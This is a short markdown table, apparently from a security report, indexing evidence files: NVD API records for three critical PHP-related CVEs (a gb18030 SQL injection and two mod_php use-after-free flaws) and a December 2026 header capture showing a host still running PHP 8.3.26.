| [`db_nitrr_evidence/cve_2026_151070_nvd.json`](db_nitrr_evidence/cve_2026_151070_nvd.json) | NVD API response for CVE-2026-151070 (CVSS 9.3, SQL injection via gb18030) |
| [`db_nitrr_evidence/cve_2026_150630_nvd.json`](db_nitrr_evidence/cve_2026_150630_nvd.json) | NVD API response for CVE-2026-150630 (CVSS 9.2, mod_php UAF via virtual()/SSI) |
| [`db_nitrr_evidence/cve_2026_151113_nvd.json`](db_nitrr_evidence/cve_2026_151113_nvd.json) | NVD API response for CVE-2026-151113 (CVSS 9.2, mod_php UAF via internal redirect) |
| [`db_nitrr_evidence/recheck_2026_12_19_headers.txt`](db_nitrr_evidence/recheck_2026_12_19_headers.txt) | Full HTTP response headers captured live 2026-12-19, confirming PHP/8.3.26 still running |
